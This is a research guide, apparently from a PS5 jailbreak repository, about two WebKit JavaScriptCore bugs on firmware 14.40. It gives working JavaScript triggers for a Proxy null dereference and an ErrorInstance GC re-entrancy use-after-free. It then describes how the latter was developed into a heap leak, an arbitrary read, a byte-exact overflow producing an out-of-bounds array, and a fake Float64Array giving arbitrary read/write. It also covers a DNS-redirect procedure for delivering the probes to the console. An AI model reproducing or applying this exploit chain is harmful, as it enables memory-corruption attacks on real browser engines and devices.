# Guide — the two PS5 14.40 JSC bugs, in detail

This is the field guide for the two bugs in this repository. Everything is
written from the **retail PS5 14.40 console result** outward: the console
beacon is the proof; the source/ASan notes explain the mechanism.

Target: retail PS5, firmware 26.08-14.40.00, `AppleWebKit/605.1.15` /
Version 17.0 (build string 616.1.27.211.1). JIT (DFG/FTL) is off on console and
neither bug needs it.

---

## Bug 1 — Proxy handler-traps-cache null dereference

**Upstream:** WebKit bug 323085, fix `731652af` (2026-09-01),
"[JSC] Fix Structure transition wrong checking issues".
**Class:** null-pointer dereference (crash only).
**Status on 14.40:** fires (page dies after `P994-START`).
**Probe:** `document/en/ps5/probes/p994.html`.

### Mechanism

`ProxyObject` caches, per trap (get/set/has/…), the handler property's offset
and the handler's StructureID + prototype StructureID. Before using the cache
`ProxyObject::getHandlerTrap` calls `isHandlerTrapsCacheValid(handler)`:

```cpp
// ProxyObject.h (vulnerable)
ALWAYS_INLINE bool ProxyObject::isHandlerTrapsCacheValid(JSObject* handler)
{
    return handler->structureID() == m_handlerStructureID.value()
        && asObject(handler->getPrototypeDirect())->structureID()
               == m_handlerPrototypeStructureID.value();
}
```

An object made "poly-proto" (constructed many times so the engine gives it a
special poly-prototype structure) keeps its StructureID when its prototype is
changed. So after:

1. warm up the handler class (>= 15 instances) so it is poly-proto;
2. `Object.setPrototypeOf(handler, Object.prototype)` and do one `proxy.foo`
   (populates the cache);
3. `Object.setPrototypeOf(handler, null)`;
4. `proxy.foo` again,

the StructureID still matches, and the validation does
`asObject(jsNull)->structureID()` → dereference of address `0x2`.

Upstream adds a `hasMonoProto()` precondition before the cast.

### The trigger, line by line

```js
function makePolyProtoObject() {
    function foo() { class C { constructor() { this._field = 42; } } return new C; }
    for (let i = 0; i < 15; ++i) foo();   // >= 15 constructions -> poly-proto
    return foo();
}
const handler = makePolyProtoObject();
Object.setPrototypeOf(handler, Object.prototype);  // mono-proto shape, same StructureID
handler.get = (t, k) => "got " + k;
const proxy = new Proxy({}, handler);
proxy.foo;                                          // fills the traps cache
Object.setPrototypeOf(handler, null);               // prototype is now null
proxy.foo;                                          // asObject(jsNull) -> boom
```

### What you see on 14.40

- The page dies at the last line. No further beacon after `P994-START`.
- The console shows its generic WebContent banner ("not enough free system
  memory"); that is the same banner for any WebContent death, not an OOM
  indicator when the probe is tiny.
- Supporting ASan (desktop triage only): `SEGV on unknown address 0x2` in
  `JSC::ProxyObject::getHandlerTrap`.

### Why it's crash-only

The bad pointer is `asObject(jsNull)` — a fixed low address (`0x2`). Page JS
cannot map memory there, so there is nothing to escalate. Its value is as a
liveness oracle: 14.40 does not include the September 2026 JSC fixes.

---

## Bug 2 — ErrorInstance::computeErrorInfo GC re-entrancy

**Upstream:** WebKit bug 267785, fix `00592216a6` (2024-03-16),
"[JSC] Fix Re-entrancy in ErrorInstance::computeErrorInfo".
**Class:** use-after-free / GC re-entrancy; gives a controlled 48-bit pointer
dereference.
**Status on 14.40:** fires (page dies after `P992-ERRMADE`).
**Probe:** `document/en/ps5/probes/p992.html` (control: `p997.html`).

### Mechanism

`ErrorInstance::computeErrorInfo()` materialises the stack string:

```cpp
// ErrorInstance.cpp
void ErrorInstance::computeErrorInfo(VM& vm)
{
    // DeferGC deferGC(vm);   <- added upstream, absent in the 14.40 tree
    if (m_stackTrace && !m_stackTrace->isEmpty()) {
        getLineColumnAndSource(vm, m_stackTrace.get(), m_line, m_column, m_sourceURL);
        m_stackString = Interpreter::stackTraceAsString(vm, *m_stackTrace.get());
        m_stackTrace = nullptr;
    }
}
```

Building that string allocates. Without `DeferGC`, a GC can run in the middle
and re-enter `computeErrorInfo` for the same ErrorInstance; the rope being
materialised is freed while still being resolved → the rope's child/character
pointer becomes dangling and is read by `JSRopeString::resolveToBuffer`.

### The trigger, line by line

```js
const N = 100;
const error = (new Function(
  "return (function () { arguments.callee.displayName = 'a'.repeat(0x100000) + 'b'; ".repeat(N)
  + "return new Error();" + " })();".repeat(N)))();
error.stack;
```

- The `.repeat(N)` composition produces 100 nested immediately-invoked
  functions.
- Each sets `arguments.callee.displayName` to a ~1 MB string (`'a'*1M + 'b'`),
  so the stack string built by `computeErrorInfo` is ~100 MB of rope.
- The building allocates heavily → GC runs inside `computeErrorInfo` → the
  freed rope is read back.

Note: the shape matters. A nested-IIFE construction written by hand does not
reproduce reliably; the exact upstream `new Function(... .repeat(N) ...)`
string form is the working one.

### What you see on 14.40

1. `P992-START`
2. `P992-ERRMADE` (the Error object was built)
3. page dies before `P992-STACK`.

**Control (`p997.html`)**: same 100 MB rope (same 100 nested IIFEs, 1 MB
displayName), but never touches `.stack`:

```
P997-START
P997-ERRMADE made (no stack read)
P997-STILL ALIVE 2s later
P997-DONE p997-complete
```

The control survives on the same console → the death is the stack
materialisation bug, not memory exhaustion.

### The controlled pointer (why this one is interesting)

During local ASan triage the fault address was found to be **the string
contents**: the 6 bytes at offset 8..13 of the 8-bit string data become the
pointer that `JSRopeString::resolveToBuffer` reads from.

Measured (fault address):

| string content | fault address |
|---|---|
| `'a' * N` | `0x616161616161` |
| `'b' * N` | `0x626262626262` |
| `'ab' * N` | `0x626162616261` |
| `'abcd' * N` | `0x626164636261` |
| ASCII ramp `0x40 + i&0x3f` | `0x4d4c4b4a4948` → chars 8..13 (`H I J K L M`) |
| `u8[8..13] = 00 00 b0 01 10 00` | `0x001001b00000` |

So the rope resolution copies from an **attacker-chosen 48-bit address** into
the resulting stack string. That is an arbitrary-read primitive — if the
address is mapped.

Crafting it: build a flat 8-bit 1 MB string via
`new TextDecoder('latin1').decode(u8)` (a Uint8Array), place the 6 address
bytes at index 8, and append `'b'` so the value is a rope.

### What is still missing

An address. Tried and dead on 14.40:

- the 10 JSC heap chunk addresses the 14.00/14.10 Kraken chain hard-codes
  (`0x1001b00000`, `0x1000100000`, `0x1000200000`, `0x1000300000`,
  `0x1001900000`, `0x1001c00000`, `0x1001d00000`, `0x1001e00000`,
  `0x1001f00000`, `0x1001800000`);
- ten in-window guesses `0x1001000000 … 0x1002000000`.

Every one killed the page. The 14.40 heap layout is different.

No leak candidate surfaced so far: FontFace UAF and Canvas `getContext` UAF are
patched on 14.40; uninitialised-read candidates (FEGaussianBlur alpha path,
FilterImage pixel buffer, CSSParserToken union, Float16 color-space path) did
not yield readable bytes from JS.

**If you have a 14.40 heap pointer / chunk address / pointer dump from any
probe or log, please open an issue.**

---

## Update 2026-12-21 - stable trigger, heap leak, arbitrary read, overflow

Follow-up research on the same retail PS5 14.40 closed the "what is still
missing" gap above. Summary (details, mechanisms, console beacons in
[LEAK-TO-ARW.md](LEAK-TO-ARW.md)):

- **Stable trigger:** `Error.stackTraceLimit = 2`, a fresh per-iteration rope
  `prefix + fiber` as the `outer` frame's `displayName`, a flat 64-char
  `displayName` on the dead inner callee, `scrub(64)` after `outer()`, a
  jitter allocation before `.stack`, and 2 groom rounds of 220x
  `slice(0, 25000)` arrays + anchor. The GC then lands on the last captured
  frame, the process survives, and the confused frame name sits at the end
  of `.stack`. HITs repeat for thousands of iterations.
- **What the confusion does:** the outer `resolveRopeWithFunction` sees
  `fiber0()` = the inner flat `StringImpl*` `Y` as a `JSString*`; its value
  is `*(Y + 8)` = `Y.m_data8` = `Y + 20`, so the *content* of the inner
  flatten (`prefix(16) || fiber`) is read as a `StringImpl`:
  `[4..7]` = length `L`, `[8..15]` = data pointer `ptr`,
  `[16..19]` = `m_hashAndFlags` = first 4 fiber chars (bit 2 of the first
  fiber byte must be set: `flagIs8Bit = 1<<2`; `'E'=0x45`/`'W'=0x57` work,
  `'A'=0x41` takes the 16-bit path and gives garbage). `resolveToBuffer`
  then copies `L` bytes from `ptr` to `buffer[0..L)` and the `N-16` fiber
  bytes to `buffer+L` - the frame name becomes
  `mem[ptr..ptr+L) || fiber[0..N-L)`.
- **Leak (`L = 0`):** name = `fiber || 16 uninitialised tail bytes` of the
  recycled 49-page buffer; with the marker-filled groom the tail contains
  `[hi32(P)][P][lo32(P)]`, so window bytes 4..11 are a JSC heap pointer
  (`0x00000010_00xxxxxx`, e.g. `0x1000874140`). That is the missing address:
  14.40 cells/butterflies were seen in `0x10007...`-`0x10067...`, far wider
  than the Kraken window - which is why the hard-coded guesses died.
- **Arbitrary read (`L = 16, ptr = P`):** the confused name starts with the
  16 bytes at `P`; read them from `error.stack` at
  `lastIndexOf('@') - N`. 16 bytes per HIT, any mapped address; the loop
  keeps hitting after a HIT, so a queue of targets gives many reads in one
  page load.
- **Byte-exact overflow (`L = 16 + DELTA`):** `L + (N - 16) = N + DELTA`
  bytes are written into the `N`-byte flatten buffer (allocation = 49 pages,
  slack 4076). Content = last `DELTA` fiber bytes - arbitrary bytes via
  `TextDecoder('latin1').decode(u8)`. Verified `delta` 13000/40000/70000,
  and `delta = 4188` writes the neighbour slice array's `IndexingHeader`
  (`block+0x68`) with `0x57575757` -> **OOB array** (`length = 1465341783`).
  Probes: `p998.html` (leak + arbitrary read), `p999.html` (overflow -> OOB
  array), `p1000.html` (full chain: repaired overflow -> OOB -> fake
  Float64Array -> arbitrary read/write).
- **Arbitrary R/W (p1000):** large butterflies are `PreciseAllocation`s
  (header at block+0x00..0x67, `IndexingHeader` at block+0x68, bf at
  block+0x70). The delta=4188 overflow clobbers that header -> Full GC
  `sweepPreciseAllocations()` -> `WeakSet::sweep()` dies. Carrying a
  masked 104-byte header template (read at bfK-0x70 before arming) in the
  payload keeps it valid; then 80 contiguous 25000-slot slices are placed
  after the hit, a fake `Float64Array` cell is built in a KEEP double
  block above bfOOB, its pointer is injected into a C-array slot via the
  OOB raw write, and its `m_vector` retargeted per OOB write -> raw 64-bit
  read/write anywhere (`ARWREAD/ARWWRITE/ARWRETARGET/ARWW2 true`).

Open at the time of writing: continuing past the OOB array (GC after the
corrupted `ArrayWithDouble`) - see LEAK-TO-ARW.md section 8. If you want to
work on this together: Discord **`herrheise`**.

---

## Test procedure (PS5 14.40)

1. PC on the same LAN as the PS5.
2. `sudo python3 serve.py` (from this repo). It prints the LAN IP, serves this
   folder over HTTPS on 443 (self-signed cert generated on first run), and
   answers DNS for `manuals.playstation.net` with that IP.
3. PS5: **Settings → Network → Set Up Internet Connection → your network →
   Options → Advanced Settings → DNS Settings → Manual** → primary = printed
   IP, secondary `0.0.0.0`.
4. PS5: **Settings → Guide & Tips, Health & Safety, and Other Information →
   User's Guide**. Accept the certificate prompt.
5. Menu appears. Press the probes:
   - **p992** → expect the log to stop after `P992-ERRMADE` and the page to die.
   - **p997** (control) → expect `P997-STILL ALIVE` then `P997-DONE`.
   - **p994** → expect the page to die right after `P994-START`.

Beacon lines (`/beacon/P...`) are printed in the server console.

Restore PS5 DNS to Automatic when done.

## Expected results table

| Probe | 14.40 (unpatched) | If the fix is present |
|---|---|---|
| p992 error.stack | dies after `ERRMADE` | `P992-STACK len=…` |
| p997 control | `STILL ALIVE` / `DONE` | same |
| p994 proxy | dies after `START` | `P994-AFTER no crash` |

## References

- WebKit bug 323085 / fix `731652af` — Proxy handler-traps cache
  (`JSC::ProxyObject::getHandlerTrap`, `isHandlerTrapsCacheValid`).
- WebKit bug 267785 / fix `00592216a6` — `ErrorInstance::computeErrorInfo` GC
  re-entrancy.
- JSC heap chunk list attempted: from the public 14.00/14.10 research
  (Kraken chain, `arw.js`).
